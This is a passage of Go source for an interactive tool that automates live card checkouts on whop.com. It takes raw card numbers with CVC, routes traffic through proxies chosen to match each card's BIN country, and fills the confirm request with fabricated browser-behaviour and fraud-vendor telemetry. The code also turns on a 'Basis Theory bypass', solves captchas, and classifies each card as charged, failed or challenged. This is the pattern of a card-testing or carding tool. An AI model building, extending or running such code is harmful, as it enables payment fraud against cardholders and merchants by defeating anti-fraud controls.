			r.lineOutcome("Post-confirm", poll3.status, confirmKind, confirmDetail)
			r.logf("Post-confirm → %s: %s", confirmKind, truncRunes(confirmDetail, 120))
		}
	}

	// ── Final poll loop ──
	settleGrace := envFloat("WP_SETTLE_GRACE", 25.0, 10.0, 600.0)
	pollBudget := cfg.PollBudget
	waited := 0.0
	attempt := 1
	t0 := time.Now()
	lastData := map[string]any{}
	if snap, ok := poll3.jsonMap(); ok {
		lastData = snap
	}
	var settleSince *time.Time
	if confirmKind == "pending" && strField(lastData, "status") == "completed" && lower(asMap(lastData["payment"])["status"]) == "processing" {
		now := time.Now()
		settleSince = &now
		r.lineInfo(fmt.Sprintf("Charge accepted — awaiting processor settle (max %ds)", int(settleGrace)))
	}
	lastShown := formatSession(confirmSnap)
	for confirmKind == "pending" && waited < pollBudget {
		delay := 3.0
		if len(lastData) > 0 {
			delay = pollDelay(lastData, 3.0)
		}
		sleepSec(math.Max(0.4, delay+randFloat(-0.35, 0.35)))
		attempt++
		poll3, err = apiGet()
		if err != nil {
			// NOTE: the Python reference lets this exception escape run_checkout;
			// here it terminates as an unknown/network outcome instead.
			r.logf("Poll error: %s", truncRunes(err.Error(), 120))
			return "unknown", "network error: " + truncRunes(err.Error(), 200)
		}
		if pd, ok := poll3.jsonMap(); ok {
			lastData = pd
		} else {
			lastData = map[string]any{}
		}
		confirmKind, confirmDetail = checkoutOutcome(poll3)
		r.lineOutcome(fmt.Sprintf("Check %d", attempt), poll3.status, confirmKind, confirmDetail)
		shown := formatSession(describeSession(poll3))
		if shown != lastShown {
			r.logf("Server → %s", shown)
			lastShown = shown
		}
		if confirmKind == "action" {
			hr := runHandlers(poll3)
			if hr.terminal {
				r.section(12, "FINAL STATUS")
				rc.yunoDebugSummary()
				return hr.kind, hr.detail
			}
			if hr.handled {
				sleepSec(0.5)
				poll3, err = apiGet()
				if err != nil {
					r.logf("Post-confirm poll error: %s", truncRunes(err.Error(), 120))
					return "unknown", "network error: " + truncRunes(err.Error(), 200)
				}
				confirmKind, confirmDetail = checkoutOutcome(poll3)
				r.lineOutcome(fmt.Sprintf("Post-confirm %d", attempt), poll3.status, confirmKind, confirmDetail)
				r.logf("Post-confirm %d → %s: %s", attempt, confirmKind, truncRunes(confirmDetail, 100))
			}
		}
		if confirmKind == "pending" && strField(lastData, "status") == "completed" && lower(asMap(lastData["payment"])["status"]) == "processing" {
			if settleSince == nil {
				now := time.Now()
				settleSince = &now
				r.lineInfo(fmt.Sprintf("Charge accepted — awaiting processor settle (max %ds)", int(settleGrace)))
			}
		} else if confirmKind != "pending" {
			settleSince = nil
		}
		waited = time.Since(t0).Seconds()
		if settleSince != nil && time.Since(*settleSince).Seconds() >= settleGrace {
			r.lineWarn(fmt.Sprintf("No processor answer in %ds — not charged (incomplete)", int(settleGrace)))
			break
		}
		if time.Since(t0).Seconds() >= settleGrace && truthy(lastData["payment"]) {
			r.lineWarn(fmt.Sprintf("No resolution in %ds after confirm — stopping", int(settleGrace)))
			break
		}
	}

	if confirmKind == "pending" {
		data := lastData
		if len(data) == 0 {
			if pd, ok := poll3.jsonMap(); ok {
				data = pd
			} else {
				data = map[string]any{}
			}
		}
		k, d := pendingTailOutcome(data, confirmDetail, waited, settleSince)
		r.section(12, "FINAL STATUS")
		r.debugf("Final poll: attempts=%d waited=%.1fs kind=%s", attempt, waited, k)
		rc.yunoDebugSummary()
		return k, d
	}

	finalKind := confirmKind
	finalDetail := confirmDetail
	if confirmKind == "unknown" {
		finalKind, finalDetail = submitKind, submitDetail
	}
	r.section(12, "FINAL STATUS")
	r.debugf("Final poll: attempts=%d waited=%.1fs kind=%s", attempt, waited, finalKind)
	rc.yunoDebugSummary()
	return finalKind, finalDetail
}

// yunoDebugSummary logs the Yuno/ACS details captured on the run context at
// the end of a run (debug mode only). It never prints PAN/CVC.
func (rc *runCtx) yunoDebugSummary() {
	st := rc.yuno
	if st == nil || !rc.r.isDebug() {
		return
	}
	rc.r.debugf("Yuno/3DS state: page_session=%s checkout_session=%s status=%s/%s provider_action=%s response_code=%s",
		st.PageSession, st.CheckoutSession, st.YunoStatus, st.YunoSubStatus, st.ProviderAction, st.ResponseCode)
	if st.ACSURL != "" {
		rc.r.debugf("Yuno/ACS challenge: type=%s title=%q issuer_page_headline=%q acsUrl=%s acsTransID=%s init_url=%s",
			st.ChallengeType, st.ACSHTMLTitle, st.ACSHeadline, st.ACSURL, st.ACSTransID, st.InitURL)
		rc.r.debugf("Yuno/ACS details: merchant=%q amount=%q card=%q presto=%v otp=%v passkey=%v mav=%v contacts=%d qr=%s",
			st.DetailsMerchant, st.DetailsAmount, st.DetailsCard, st.PrestoOffered, st.OTPOffered, st.PasskeyOffered, st.MAVOffered, len(st.Contacts), st.QRCodeLink)
	}
	if st.CResTransStatus != "" || st.VerifyStatus != "" || st.FinalYunoStatus != "" {
		rc.r.debugf("Yuno/3DS result: cres_transStatus=%s verify_http=%s verify_body=%q final_yuno=%s/%s tx_code=%s",
			st.CResTransStatus, st.VerifyStatus, truncRunes(st.VerifyBody, 160), st.FinalYunoStatus, st.FinalYunoSub, st.FinalTxCode)
	}
}

// buildCtokBody assembles the /confirmation-tokens request body.
func buildCtokBody(sellerID, btToken string, billingDetails map[string]any, checkoutURL string, browserInfo map[string]any) map[string]any {
	return map[string]any{
		"account_id": sellerID,
		"payment_method": map[string]any{
			"type":     "card",
			"category": "card",
			"card":     map[string]any{"token": btToken},
		},
		"billing_details": billingDetails,
		"return_url":      checkoutURL,
		"browser_info":    browserInfo,
	}
}

// buildConfirmBody assembles the /confirm request body.
func buildConfirmBody(sessionSecret, confirmationToken, email, ssk string, behaviourElapsed, behaviourHidden int, build string) map[string]any {
	return map[string]any{
		"client_secret": sessionSecret,
		"browser_behavior_v1": map[string]any{
			"elapsed_ms":   behaviourElapsed,
			"visible_ms":   behaviourElapsed - behaviourHidden,
			"hidden_ms":    behaviourHidden,
			"submit_count": 1,
			"fields": map[string]any{
				"email": map[string]any{"rendered": true, "editable": false, "prefilled": email != ""},
			},
			"version": 1,
			"source":  "elements_checkout",
			"collector": map[string]any{
				"revision": 1, "attached": true, "attach_count": 1,
				"runtime": "direct", "build": build,
			},
			"sardine": map[string]any{
				"status": "success", "load_ms": randInt(3000, 7000),
				"session_key_present": ssk != "",
			},
		},
		"confirmation_token": confirmationToken,
		"attestations":       map[string]any{"tos_accepted": true},
	}
}

// pendingTailOutcome classifies a still-pending post-submit state at the end
// of the poll budget (reference L6410-6448).
func pendingTailOutcome(data map[string]any, confirmDetail string, waited float64, settleSince *time.Time) (string, string) {
	for _, key := range []string{"last_confirm_error", "blocking_error"} {
		switch e := data[key].(type) {
		case map[string]any:
			msg := firstStr(e, "message", "code")
			if msg != "" {
				return "failed", truncRunes(msg, 300)
			}
		case string:
			if e != "" {
				return "failed", truncRunes(e, 300)
			}
		}
	}
	naType := strField(asMap(data["next_action"]), "type")
	if isActionType(naType) && naType != "wait_for_payment" && naType != "complete" {
		return "action", truncRunes("action required: "+naType, 300)
	}
	pay := asMap(data["payment"])
	payStatus := lower(pay["status"])
	if strField(data, "status") == "completed" && payStatus == "processing" {
		payID := strField(pay, "id")
		settleS := "?"
		if settleSince != nil {
			settleS = fmt.Sprintf("%ds", int(time.Since(*settleSince).Seconds()))
		}
		payPart := ""
		if payID != "" {
			payPart = " (" + payID + ")"
		}
		detail := fmt.Sprintf("payment processing%s · no processor answer in %s — not charged (incomplete)", payPart, settleS)
		return "pending", truncRunes(detail, 300)
	}
	detail := fmt.Sprintf("timed out after %ds — processor did not resolve (last: %s)", int(waited), confirmDetail)
	return "timeout", truncRunes(detail, 300)
}

// ── Interactive CLI ─────────────────────────────────────────────────────────

// stepLog collects every emitted progress line and writes it to the terminal.
// Outgoing messages already carry their own B&W row formatting ([ OK ], [WARN],
// ...); anything that does not carry a recognized prefix is printed with the
// [ OK ] tag for backwards compatibility with callers that only use logf.
type stepLog struct {
	mu  sync.Mutex
	w   io.Writer
	all []string
}

func (s *stepLog) emit(msg string) {
	msg = strings.ReplaceAll(msg, "\n", " ")
	s.mu.Lock()
	s.all = append(s.all, msg)
	if s.w != nil {
		fmt.Fprintln(s.w, "  "+tagInfo+"  "+msg)
	}
	s.mu.Unlock()
}

// runReport is the structured result kept for tests and optional callers.
type runReport struct {
	Kind       string   `json:"kind"`
	Detail     string   `json:"detail"`
	Checkout   string   `json:"checkout"`
	Email      string   `json:"email"`
	Card       string   `json:"card"`
	Amount     string   `json:"amount,omitempty"`
	Currency   string   `json:"currency,omitempty"`
	Debug      bool     `json:"debug"`
	ElapsedSec float64  `json:"elapsed_sec"`
	Steps      []string `json:"steps,omitempty"`
}

// prompter reads answers from the terminal. in is a *bufio.Reader over stdin
// when interactive; tests feed a strings.Reader instead.
type prompter struct {
	in  *bufio.Reader
	out io.Writer
	ctx context.Context // optional; when set, Ctrl-C / cancel unblocks readLine
}

// readLine returns one trimmed line. io.EOF (with or without a trailing line)
// stops the prompt loop; the caller maps it to exit code 2. When ctx is set
// and cancels while waiting (Ctrl-C), the blocking ReadString is abandoned
// and ctx.Err() is returned so the prompt loop exits immediately.
func (p *prompter) readLine(label string) (string, error) {
	if p.out != nil {
		fmt.Fprint(p.out, label)
	}
	var line string
	var err error
	if p.ctx != nil {
		select {
		case <-p.ctx.Done():
			return "", p.ctx.Err()
		default:
		}
		type readRes struct {
			line string
			err  error
		}
		ch := make(chan readRes, 1)
		go func() {
			l, e := p.in.ReadString('\n')
			ch <- readRes{l, e}
		}()
		select {
		case <-p.ctx.Done():
			return "", p.ctx.Err()
		case r := <-ch:
			line, err = r.line, r.err
		}
	} else {
		line, err = p.in.ReadString('\n')
	}
	if err != nil && line == "" {
		return "", err
	}
	line = strings.TrimRight(line, "\r\n")
	line = strings.TrimSpace(line)
	if err != nil {
		// Trailing text without newline: return it, next call reports EOF.
		if line == "" {
			return "", err
		}
		return line, nil
	}
	return line, nil
}

// askYesNo parses y/yes and n/no/blank; anything else reprompts. blank takes
// def. Returns the answer and io.EOF when the input ends.
func (p *prompter) askYesNo(label string, def bool) (bool, error) {
	for {
		raw, err := p.readLine(label)
		if err != nil {
			return false, err
		}
		if v, ok := parseYesNo(raw, def); ok {
			return v, nil
		}
		fmt.Fprintln(p.out, "  "+tagWarn+"  answer y or n")
	}
}

// parseYesNo interprets a y/N answer. Blank returns def; unknown returns ok=false.
func parseYesNo(raw string, def bool) (val bool, ok bool) {
	switch strings.ToLower(strings.TrimSpace(raw)) {
	case "":
		return def, true
	case "y", "yes":
		return true, true
	case "n", "no":
		return false, true
	}
	return false, false
}

// askCheckout prompts for a checkout URL or ID with reprompt on invalid input.
func (p *prompter) askCheckout() (string, error) {
	for {
		raw, err := p.readLine("  Checkout URL or ID  › ")
		if err != nil {
			return "", err
		}
		cid := parseCheckout(raw)
		if validCheckoutID(cid) {
			return cid, nil
		}
		fmt.Fprintln(p.out, "  "+tagWarn+"  enter a whop.com checkout URL or a plan_/ch_ id")
	}
}

// validCheckoutID accepts a plan_/ch_ id or a product link path; anything
// else (e.g. a stray flag or plain word) reprompts.
func validCheckoutID(cid string) bool {
	if cid == "" || strings.ContainsAny(cid, " \t") {
		return false
	}
	base := strings.SplitN(cid, "?", 2)[0]
	return strings.HasPrefix(base, "plan_") || strings.HasPrefix(base, "ch_") || strings.Contains(base, "/")
}

// askCard prompts for CC|MM|YY|CVC with reprompt on invalid input.
func (p *prompter) askCard() (card, error) {
	for {
		raw, err := p.readLine("  Card (CC|MM|YY|CVC) › ")
		if err != nil {
			return card{}, err
		}
		c, cerr := parseCard(raw)
		if cerr == nil {
			return c, nil
		}
		fmt.Fprintln(p.out, "  "+tagWarn+"  "+cerr.Error())
	}
}

// askEmail prompts for a billing email with reprompt on invalid input.
func (p *prompter) askEmail() (string, error) {
	for {
		raw, err := p.readLine("  Email               › ")
		if err != nil {
			return "", err
		}
		if at := strings.Index(raw, "@"); at > 0 && at < len(raw)-1 && !strings.ContainsAny(raw, " \t") {
			return raw, nil
		}
		fmt.Fprintln(p.out, "  "+tagWarn+"  enter a valid email address")
	}
}

// askProxy prompts for blank (direct), a single proxy, a ";" / "," list, or a
// path to a proxy-list file. Any invalid entry reprompts.
func (p *prompter) askProxy() ([]*url.URL, string, error) {
	for {
		raw, err := p.readLine("  Proxy (blank = direct) › ")
		if err != nil {
			return nil, "", err
		}
		list, bad := parseProxyList(raw)
		if len(bad) > 0 {
			for _, b := range bad {
				fmt.Fprintln(p.out, "  "+tagWarn+"  proxy: "+b)
			}
			continue
		}
		return list, raw, nil
	}
}

// mockRoundTripper is used by tests to answer HTTP calls without a network.
type mockRoundTripper func(*http.Request) (*http.Response, error)

func (f mockRoundTripper) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

// preflight asks the interactive questions in order, then resolves the BIN
// and evaluates the proxy pool. All network activity happens only after the
// full input set is valid. The returned run is ready for run().
func preflight(p *prompter, ctx context.Context) (*whopRun, *runConfig, *proxyPool, error) {
	uiBanner(p.out,
		"Automated checkout · fingerprint-matched · proxy-aware",
		"Black & white UI · interactive prompts only (no flags)",
	)
	fmt.Fprintln(p.out)
	fmt.Fprintln(p.out, uiRule("01 · PREFLIGHT"))
	fmt.Fprintln(p.out, "  "+tagInfo+"  Preflight only — nothing is sent until all answers are collected; the run always proceeds live through confirm (no dry run).")
	fmt.Fprintln(p.out)

	checkoutID, err := p.askCheckout()
	if err != nil {
		return nil, nil, nil, err
	}
	cardVal, err := p.askCard()
	if err != nil {
		return nil, nil, nil, err
	}
	email, err := p.askEmail()
	if err != nil {
		return nil, nil, nil, err
	}
	proxies, proxyRaw, err := p.askProxy()
	if err != nil {
		return nil, nil, nil, err
	}
	// Defaults: Basis Theory bypass always enabled with no BIN spec (original
	// PAN/expiry unchanged) and CVC always kept unchanged (effective mode "nth").
	btCfg := btBypassConfig{Enabled: true, BINSpec: ""}
	debugOn, err := p.askYesNo("  Debug mode?         [y/N] › ", false)
	if err != nil {
		return nil, nil, nil, err
	}

	fmt.Fprintln(p.out)
	uiRow(p.out, tagOK, "Checkout", checkoutID)
	uiRow(p.out, tagOK, "Card", maskCard(cardVal.Number)+fmt.Sprintf(" · %02d/%d · CVC ***", cardVal.Month, cardVal.Year))
	uiRow(p.out, tagOK, "Email", email)
	if len(proxies) == 0 {
		if strings.TrimSpace(proxyRaw) == "" {
			uiRow(p.out, tagOK, "Proxy", "direct (no proxy)")
		} else {
			uiRow(p.out, tagWarn, "Proxy", "direct (no usable entries)")
		}
	} else {
		uiRow(p.out, tagOK, "Proxy", fmt.Sprintf("%d candidate(s) supplied", len(proxies)))
	}
	uiRow(p.out, tagOK, "Debug", onOff(debugOn))
	// BT bypass is always on by default with no BIN spec; CVC is always kept.
	uiRow(p.out, tagOK, "BT bypass", "always on · CVC kept unchanged")
	uiRow(p.out, tagOK, "BT BIN spec", "none (number/expiry unchanged)")
	uiRow(p.out, tagWarn, "Mode", "LIVE (confirm will submit payment)")

	// BIN lookup runs before proxy selection and billing.
	bin := lookupBin(ctx, cardVal.Number)
	if bin.Valid() {
		uiRow(p.out, tagOK, "BIN country", bin.Country+" (via "+orDash(bin.Provider)+")")
	} else {
		uiRow(p.out, tagWarn, "BIN country", "lookup failed — billing defaults to US")
	}

	// Proxy pool: health-check each candidate via ipinfo.io (egress IP and
	// country); prefer a healthy egress matching the card BIN country, else the
	// first healthy one. Strict egress (default ON) refuses the direct
	// datacenter fallback when candidates were supplied: a failed/absent
	// country match aborts with proxy_unavailable / proxy_country_mismatch.
	// WP_STRICT_EGRESS=0 restores the legacy warn-and-go-direct behavior.
	strictEgress := true
	switch strings.ToLower(strings.TrimSpace(os.Getenv("WP_STRICT_EGRESS"))) {
	case "0", "false", "no", "off":
		strictEgress = false
	}
	var pool *proxyPool
	var proxy *url.URL
	var egress *proxyCheckResult
	if len(proxies) > 0 {
		pool = buildProxyPool(ctx, proxies, nil)
		sel := pool.selectProxy(bin.Country)
		if sel != nil {
			pool.Direct = false
			proxy = sel.Proxy
			if strictEgress && bin.Valid() && bin.Country != "" && sel.Egress.country != bin.Country {
				return nil, nil, nil, fmt.Errorf("proxy_country_mismatch · best healthy egress %s != card BIN country %s — add a proxy in %s or set WP_STRICT_EGRESS=0", orDash(sel.Egress.country), bin.Country, bin.Country)
			}
		} else {
			pool.Direct = true
			pool.Warned = true
			if strictEgress {
				why := "no healthy proxy candidate"
				if bin.Valid() && bin.Country != "" {
					why = fmt.Sprintf("no healthy proxy candidate with egress country %s (card BIN country)", bin.Country)
				}
				return nil, nil, nil, fmt.Errorf("proxy_unavailable · %s — direct datacenter egress raises fraud risk; add working proxies or set WP_STRICT_EGRESS=0", why)
			}
		}
	}
	if debugOn || pool != nil {
		fmt.Fprintln(p.out)
		fmt.Fprintln(p.out, uiRule("PROXY CANDIDATES"))
		if pool != nil && len(pool.Candidates) > 0 {
			renderProxyTable(p.out, pool, bin.Country)
		} else {
			p.out.Write([]byte("  " + tagInfo + "  no proxied candidates — host egress is checked\n"))
		}
	}
	if pool != nil {
		if pool.Direct {
			fmt.Fprintln(p.out, "  "+tagWarn+"  no healthy proxy candidate — falling back to DIRECT connection; host IP will be exposed")
		} else if pool.Selected != nil {
			uiRow(p.out, tagOK, "Selected proxy", fmt.Sprintf("#%d (%s)", pool.Selected.Index, pool.Selected.Display))
			if bin.Valid() && pool.Selected.Egress.country == bin.Country {
				uiRow(p.out, tagOK, "Egress match", "egress country == card BIN country "+bin.Country)
			} else {
				uiRow(p.out, tagInfo, "Egress match", "no candidate matched card BIN country — using first healthy proxy")
			}
		}
		eg := checkProxy(ctx, proxy)
		egress = &eg
		uiRow(p.out, tagOK, "Egress", fmt.Sprintf("%s (IP %s) via %s", orDash(eg.country), orDash(maskedIP(eg.ip)), egressHow(proxy)))
	} else {
		eg := checkProxy(ctx, nil)
		egress = &eg
		if eg.ip != "" {
			uiRow(p.out, tagOK, "Egress", fmt.Sprintf("%s (IP %s) via direct connection", orDash(eg.country), eg.ip))
		} else {
			uiRow(p.out, tagWarn, "Egress", "ipinfo lookup failed ("+orDash(eg.errMsg)+") — continuing")
		}
	}

	pollBudget := envFloat("WP_POLL_BUDGET", 600, 0, 86400)
	capsKey := strings.TrimSpace(os.Getenv("WP_CAPSOLVER_KEY"))
	deviceKey := strings.TrimSpace(os.Getenv("WP_DEVICE_KEY"))

	cfg := &runConfig{
		Checkout:   checkoutID,
		Card:       cardVal,
		Email:      email,
		Proxy:      proxy,
		ProxyRaw:   proxyRaw,
		Debug:      debugOn,
		PollBudget: pollBudget,
		FillMin:    15,
		FillMax:    40,
		APIVersion: defaultAPIVersion,
		BTKey:      defaultBTAPIKey,
		WhopBuild:  defaultWhopBuild,
		StripePK:   defaultStripePK,
		DeviceKey:  deviceKey,
		Bin:        bin,
		Egress:     egress,
		BTBypass:   btCfg,
	}
	if pool != nil {
		cfg.RotateProxy = func(used *url.URL) *url.URL {
			next := pool.nextHealthy(used)
			if next == nil {
				return nil
			}
			return next.Proxy
		}
	}
	r := &whopRun{
		cfg:              cfg,
		ch:               newChallengeState(capsKey, nil),
		challengeEnabled: true,
		debug:            debugOn,
		bin:              bin,
		egress:           egress,
	}
	return r, cfg, pool, nil
}

func maskedIP(ip string) string {
	if ip == "" {
		return "?"
	}
	return ip
}

func egressHow(proxy *url.URL) string {
	if proxy == nil {
		return "direct connection"
	}
	return "proxy " + maskProxy(proxy.String())
}

func onOff(b bool) string {
	if b {
		return "on"
	}
	return "off"
}

func envInt(name string, def, lo, hi int) int {
	raw := strings.TrimSpace(os.Getenv(name))
	if raw == "" {
		return def
	}
	n, err := strconv.Atoi(raw)
	if err != nil {
		return def
	}
	if n < lo {
		return lo
	}
	if n > hi {
		return hi
	}
	return n
}

// main runs the interactive prompts and the checkout flow, then maps the final
// outcome to an exit code: 0 ok/pending/action, 1 failed/timeout, 2 input error,
// 130 interrupted.
func main() {
	os.Exit(runMain(os.Stdin, os.Stdout, os.Stderr, nil))
}

// runMain is main with injectable streams and an optional context (tests call
// it directly with a pipe or a strings.Reader).
func runMain(stdin io.Reader, stdout, stderr io.Writer, parent context.Context) int {
	started := time.Now()
	if stdout == nil {
		stdout = io.Discard
	}
	if stderr == nil {
		stderr = io.Discard
	}
	if stdin == nil {
		stdin = strings.NewReader("")
	}
	if parent == nil {
		parent = context.Background()
	}
	ctx, stop := signal.NotifyContext(parent, os.Interrupt)
	defer stop()

	p := &prompter{in: bufio.NewReader(stdin), out: stdout, ctx: ctx}
	steps := &stepLog{w: stdout}

	// ContextSetter is a tiny hook tests use to observe (and optionally cancel)
	// the run context before any flow starts.
	if v := parent.Value("test-run-context-cancel"); v != nil {
		if cancel, ok := v.(context.CancelFunc); ok {
			cancel()
		}
	}

	fmt.Fprintln(p.out)
	finish := func(code int, kind, detail string, cfg *runConfig, r *whopRun) int {
		elapsed := time.Since(started).Seconds()
		fmt.Fprintln(p.out)
		if kind == "" {
			kind = "failed"
		}
		tag := outcomeTags[kind]
		if tag == "" {
			tag = tagWarn
		}
		fmt.Fprintln(p.out, uiRule("OUTCOME"))
		uiRow(p.out, tag, "Result", kind)
		if detail != "" {
			for i, ln := range wrapText(detail, 58) {
				if i == 0 {
					uiRow(p.out, tag, "Detail", ln)
				} else {
					uiRow(p.out, "", "", ln)
				}
			}
		}
		if r != nil && r.amountStr != "" {
			uiRow(p.out, tagInfo, "Amount", r.amountStr)
		}
		if cfg != nil {
			uiRow(p.out, tagInfo, "Debug", onOff(cfg.Debug))
		}
		uiRow(p.out, tagInfo, "Elapsed", fmt.Sprintf("%.1fs", elapsed))
		writeWPResultFile(kind, detail, cfg, r)
		return code
	}

	r, cfg, _, err := preflight(p, ctx)
	if err != nil {
		msg := "input ended before all answers were read"
		if !errors.Is(err, io.EOF) && strings.TrimSpace(err.Error()) != "" {
			msg = err.Error()
		}
		if ctx.Err() != nil {
			msg = "interrupted"
		}
		fmt.Fprintln(p.out, "  "+tagFail+"  "+msg+" — nothing sent")
		code := 2
		if ctx.Err() != nil {
			code = 130
		}
		return finish(code, "failed", msg, nil, nil)
	}
	r.out = stdout
	r.emit = steps.emit
	r.ch = newChallengeState(strings.TrimSpace(os.Getenv("WP_CAPSOLVER_KEY")), steps.emit)
	r.ids = newDeviceStore()
	r.debug = cfg.Debug
	r.cfg = cfg

	timeout := envFloat("WP_TIMEOUT", 0, 0, 86400)
	runCtx := ctx
	var cancel context.CancelFunc
	if timeout > 0 {
		runCtx, cancel = context.WithTimeout(ctx, time.Duration(timeout*float64(time.Second)))
		defer cancel()
	}
	if ctx.Err() != nil {
		// Ctrl-C arrived during preflight or right after it: stop before any
		// checkout traffic is sent.
		fmt.Fprintln(p.out, "  "+tagWarn+"  interrupted — nothing sent")
		return finish(130, "failed", "interrupted", cfg, r)
	}

	fmt.Fprintln(p.out)
	kind, detail := r.run(runCtx, cfg)
	if ctx.Err() != nil && kind != "ok" {
		kind = "failed"
		detail = "interrupted"
	}
	code := 1
	switch kind {
	case "ok", "pending", "action":
		code = 0
	}
	_ = stderr
	return finish(code, kind, detail, cfg, r)
}

// wpResultFile is the compact JSON written to $WP_RESULT_FILE when set.
// amount is the numeric quote total (0 when unknown); currency is the ISO code
// ("USD", ...) or "" when unknown.
type wpResultFile struct {
	Kind      string  `json:"kind"`
	Detail    string  `json:"detail"`
	AmountStr string  `json:"amount_str"`
	Amount    float64 `json:"amount"`
	Currency  string  `json:"currency"`
}

// writeWPResultFile writes the run outcome to $WP_RESULT_FILE when that env
// var is non-empty. It is optional: without it nothing is written. Write
// errors are ignored so they can never change the process exit code.
func writeWPResultFile(kind, detail string, cfg *runConfig, r *whopRun) {
	path := strings.TrimSpace(os.Getenv("WP_RESULT_FILE"))
	if path == "" {
		return
	}
	if kind == "" {
		kind = "failed"
	}
	res := wpResultFile{Kind: kind, Detail: detail}
	_ = cfg
	if r != nil {
		res.AmountStr = r.amountStr
		res.Amount = r.amountVal
		res.Currency = r.amountCur
	}
	b, err := json.Marshal(res)
	if err != nil {
		return
	}
	_ = os.WriteFile(path, append(b, '\n'), 0o644)
}

// wrapText wraps s on spaces at width runes (long words are kept intact).
func wrapText(s string, width int) []string {
	if width <= 0 {
		return []string{s}
	}
	words := strings.Fields(strings.ReplaceAll(strings.ReplaceAll(s, "\n", " "), "\r", " "))
	if len(words) == 0 {
		return []string{""}
	}
	var out []string
	cur := ""
	for _, w := range words {
		if cur == "" {
			cur = w
			continue
		}
		if runeLen(cur)+1+runeLen(w) <= width {
			cur += " " + w
		} else {
			out = append(out, cur)
			cur = w
		}
	}
	if cur != "" {
		out = append(out, cur)
	}
	return out
}

func maskCard(number string) string {
	if len(number) <= 4 {
		return "****"
	}
	return strings.Repeat("*", len(number)-4) + number[len(number)-4:]
}

func orDash(s string) string {
	if s == "" {
		return "?"
	}
	return s
}

// ── data tables generated 1:1 from whop.py (COUNTRY_DEFAULTS, CURRENCY_COUNTRY,
// NAME_POOLS, ADDRESS_POOL, area codes, device pools) ──

var countryDefaults = map[string]countryDefault{
	"US": {timezone: "America/New_York", tzEastMin: -300, language: "en-US"},
	"CA": {timezone: "America/Toronto", tzEastMin: -300, language: "en-CA"},
	"MX": {timezone: "America/Mexico_City", tzEastMin: -360, language: "es-MX"},
	"BR": {timezone: "America/Sao_Paulo", tzEastMin: -180, language: "pt-BR"},
	"AR": {timezone: "America/Argentina/Buenos_Aires", tzEastMin: -180, language: "es-AR"},
	"CL": {timezone: "America/Santiago", tzEastMin: -240, language: "es-CL"},
	"CO": {timezone: "America/Bogota", tzEastMin: -300, language: "es-CO"},
	"GB": {timezone: "Europe/London", tzEastMin: 0, language: "en-GB"},
	"IE": {timezone: "Europe/Dublin", tzEastMin: 0, language: "en-IE"},
	"DE": {timezone: "Europe/Berlin", tzEastMin: 60, language: "de-DE"},
	"FR": {timezone: "Europe/Paris", tzEastMin: 60, language: "fr-FR"},
	"ES": {timezone: "Europe/Madrid", tzEastMin: 60, language: "es-ES"},
	"IT": {timezone: "Europe/Rome", tzEastMin: 60, language: "it-IT"},
	"NL": {timezone: "Europe/Amsterdam", tzEastMin: 60, language: "nl-NL"},
	"CH": {timezone: "Europe/Zurich", tzEastMin: 60, language: "de-CH"},
	"SE": {timezone: "Europe/Stockholm", tzEastMin: 60, language: "sv-SE"},
	"NO": {timezone: "Europe/Oslo", tzEastMin: 60, language: "nb-NO"},
	"DK": {timezone: "Europe/Copenhagen", tzEastMin: 60, language: "da-DK"},
	"FI": {timezone: "Europe/Helsinki", tzEastMin: 120, language: "fi-FI"},
	"PL": {timezone: "Europe/Warsaw", tzEastMin: 60, language: "pl-PL"},
	"TR": {timezone: "Europe/Istanbul", tzEastMin: 180, language: "tr-TR"},
	"RU": {timezone: "Europe/Moscow", tzEastMin: 180, language: "ru-RU"},
	"AE": {timezone: "Asia/Dubai", tzEastMin: 240, language: "ar-AE"},
	"SA": {timezone: "Asia/Riyadh", tzEastMin: 180, language: "ar-SA"},
	"IL": {timezone: "Asia/Jerusalem", tzEastMin: 120, language: "he-IL"},
	"IN": {timezone: "Asia/Calcutta", tzEastMin: 330, language: "en-IN"},
	"PK": {timezone: "Asia/Karachi", tzEastMin: 300, language: "en-PK"},
	"BD": {timezone: "Asia/Dhaka", tzEastMin: 360, language: "bn-BD"},
	"CN": {timezone: "Asia/Shanghai", tzEastMin: 480, language: "zh-CN"},
	"HK": {timezone: "Asia/Hong_Kong", tzEastMin: 480, language: "zh-HK"},
	"TW": {timezone: "Asia/Taipei", tzEastMin: 480, language: "zh-TW"},
	"JP": {timezone: "Asia/Tokyo", tzEastMin: 540, language: "ja-JP"},
	"KR": {timezone: "Asia/Seoul", tzEastMin: 540, language: "ko-KR"},
	"SG": {timezone: "Asia/Singapore", tzEastMin: 480, language: "en-SG"},
	"MY": {timezone: "Asia/Kuala_Lumpur", tzEastMin: 480, language: "en-MY"},
	"TH": {timezone: "Asia/Bangkok", tzEastMin: 420, language: "th-TH"},
	"ID": {timezone: "Asia/Jakarta", tzEastMin: 420, language: "id-ID"},
	"PH": {timezone: "Asia/Manila", tzEastMin: 480, language: "en-PH"},
	"VN": {timezone: "Asia/Ho_Chi_Minh", tzEastMin: 420, language: "vi-VN"},
	"AU": {timezone: "Australia/Sydney", tzEastMin: 600, language: "en-AU"},
	"NZ": {timezone: "Pacific/Auckland", tzEastMin: 720, language: "en-NZ"},
	"ZA": {timezone: "Africa/Johannesburg", tzEastMin: 120, language: "en-ZA"},
	"NG": {timezone: "Africa/Lagos", tzEastMin: 60, language: "en-NG"},
	"KE": {timezone: "Africa/Nairobi", tzEastMin: 180, language: "en-KE"},
	"EG": {timezone: "Africa/Cairo", tzEastMin: 120, language: "ar-EG"},
	"MA": {timezone: "Africa/Casablanca", tzEastMin: 60, language: "ar-MA"},
	"PT": {timezone: "Europe/Lisbon", tzEastMin: 0, language: "pt-PT"},
	"AT": {timezone: "Europe/Vienna", tzEastMin: 60, language: "de-AT"},
	"BE": {timezone: "Europe/Brussels", tzEastMin: 60, language: "nl-BE"},
	"CZ": {timezone: "Europe/Prague", tzEastMin: 60, language: "cs-CZ"},
	"GR": {timezone: "Europe/Athens", tzEastMin: 120, language: "el-GR"},
	"HU": {timezone: "Europe/Budapest", tzEastMin: 60, language: "hu-HU"},
	"RO": {timezone: "Europe/Bucharest", tzEastMin: 120, language: "ro-RO"},
	"PE": {timezone: "America/Lima", tzEastMin: -300, language: "es-PE"},
	"UA": {timezone: "Europe/Kyiv", tzEastMin: 120, language: "uk-UA"},
}

var currencyCountry = map[string]string{
	"USD": "US",
	"GBP": "GB",
	"EUR": "DE",
	"INR": "IN",
	"CAD": "CA",
	"AUD": "AU",
	"NZD": "NZ",
	"BRL": "BR",
	"MXN": "MX",
	"ARS": "AR",
